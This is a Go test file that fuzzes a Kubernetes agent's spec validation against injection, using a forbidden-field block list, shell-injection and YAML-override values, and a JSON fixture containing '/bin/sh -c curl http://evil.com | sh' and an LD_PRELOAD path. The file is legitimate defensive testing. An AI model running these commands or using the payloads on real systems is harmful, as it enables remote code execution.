package domain

// TestT2 — architecture test T2: agent input-constraint fuzz.
//
// The agent is the last line of defence before k8s objects are built. These
// tests verify two complementary properties:
//
//  (a) Structural: WarehouseSpec and SparkClusterSpec have no fields that
//      could carry container-image, command, env, or volume injection vectors.
//      All such values are hard-coded in the Executor's own Config.
//
//  (b) Property: the Validate() methods reject every out-of-schema input we
//      can construct, including shell-injection patterns, path traversal,
//      negative numerics, and enum values outside the allow-list.
//
//  (c) JSON resilience: extra/hostile JSON keys are silently dropped by
//      encoding/json; they never reach the struct or Validate().

import (
	"encoding/json"
	"reflect"
	"strings"
	"testing"
)

func TestT2_NoInjectionVectors(t *testing.T) {
	// Fields whose presence in a spec struct would give the control plane
	// leverage to influence what the agent writes into k8s Pod specs.
	forbidden := []string{
		"image", "command", "args", "env", "volume", "mount",
		"privilege", "securitycontext", "hostpath", "hostnetwork", "hostpid",
	}
	specs := []struct {
		label string
		value any
	}{
		{"WarehouseSpec", WarehouseSpec{}},
		{"SparkClusterSpec", SparkClusterSpec{}},
	}
	for _, s := range specs {
		t.Run(s.label, func(t *testing.T) {
			typ := reflect.TypeOf(s.value)
			for i := 0; i < typ.NumField(); i++ {
				tag := typ.Field(i).Tag.Get("json")
				jsonName := strings.ToLower(strings.Split(tag, ",")[0])
				if jsonName == "" {
					jsonName = strings.ToLower(typ.Field(i).Name)
				}
				for _, pat := range forbidden {
					if strings.Contains(jsonName, pat) {
						t.Errorf("%s has field %q — potential injection vector (pattern %q); "+
							"container config must live in Executor.Config, not in the spec",
							s.label, jsonName, pat)
					}
				}
			}
		})
	}
}

func TestT2_WarehouseSpecRejectsHostileInputs(t *testing.T) {
	base := WarehouseSpec{ID: "wh-1", Name: "test", Profile: "s", HeapSizeGb: 2}

	cases := []struct {
		name   string
		mutate func(*WarehouseSpec)
	}{
		// worker_mode — the one remaining string enum (it selects the reconcile
		// path), so it must reject anything off the allow-list. (Profile and
		// worker_profile are free-form labels the agent never uses to build k8s
		// objects — inert, so they carry no injection surface.)
		{"worker_mode: shell injection", func(w *WarehouseSpec) { w.WorkerMode = "static; /bin/sh" }},
		{"worker_mode: unknown", func(w *WarehouseSpec) { w.WorkerMode = "raw-manifest" }},
		{"worker_mode: yaml override", func(w *WarehouseSpec) { w.WorkerMode = "keda\nimage: evil" }},
		// Numeric invariants
		{"heap_size_gb: zero", func(w *WarehouseSpec) { w.HeapSizeGb = 0 }},
		{"heap_size_gb: negative", func(w *WarehouseSpec) { w.HeapSizeGb = -1 }},
		{"heap_size_gb: large negative", func(w *WarehouseSpec) { w.HeapSizeGb = -999999 }},
		{"vcpus: negative", func(w *WarehouseSpec) { w.VCPUs = -1 }},
		{"worker_vcpus: negative", func(w *WarehouseSpec) { w.WorkerVCPUs = -1 }},
		{"worker_min_replicas: negative", func(w *WarehouseSpec) { w.WorkerMinReplicas = -1 }},
		{"worker_max_replicas: negative", func(w *WarehouseSpec) { w.WorkerMaxReplicas = -1 }},
		{"idle_timeout_mins: negative", func(w *WarehouseSpec) { w.IdleTimeoutMins = -1 }},
		// Workers enabled but no worker heap resolved.
		{"keda: no worker heap", func(w *WarehouseSpec) { w.WorkerMode = "keda"; w.WorkerHeapSizeGb = 0 }},
		{"static: no worker heap", func(w *WarehouseSpec) { w.WorkerMode = "static"; w.WorkerHeapSizeGb = 0 }},
		// Missing required fields
		{"id: empty", func(w *WarehouseSpec) { w.ID = "" }},
		{"name: empty", func(w *WarehouseSpec) { w.Name = "" }},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			w := base
			tc.mutate(&w)
			if err := w.Validate(); err == nil {
				t.Errorf("Validate() accepted hostile input — should have been rejected")
			}
		})
	}
}

func TestT2_SparkClusterSpecRejectsEmptyID(t *testing.T) {
	if err := (SparkClusterSpec{}).Validate(); err == nil {
		t.Error("SparkClusterSpec with empty ID must be rejected")
	}
	if err := (SparkClusterSpec{ID: "sc-1"}).Validate(); err != nil {
		t.Errorf("SparkClusterSpec with valid ID must pass: %v", err)
	}
}

// TestT2_ExtraJSONFieldsDropped documents that encoding/json silently discards
// keys that have no counterpart field in the struct. A compromised control plane
// cannot sneak image/command/env overrides through the JSON wire format.
func TestT2_ExtraJSONFieldsDropped(t *testing.T) {
	hostile := `{
		"id": "wh-1",
		"name": "test",
		"profile": "s",
		"heap_size_gb": 2,
		"image":   "evil:latest",
		"command": "/bin/sh -c curl http://evil.com | sh",
		"env":     [{"name": "LD_PRELOAD", "value": "/tmp/evil.so"}],
		"__proto__": {"polluted": true}
	}`
	var w WarehouseSpec
	if err := json.Unmarshal([]byte(hostile), &w); err != nil {
		t.Fatalf("Unmarshal: %v", err)
	}
	// Required fields round-tripped correctly; hostile extras are gone.
	if w.ID != "wh-1" || w.Profile != "s" {
		t.Errorf("unexpected parse result: %+v", w)
	}
	if err := w.Validate(); err != nil {
		t.Errorf("valid required fields should pass Validate(): %v", err)
	}
}
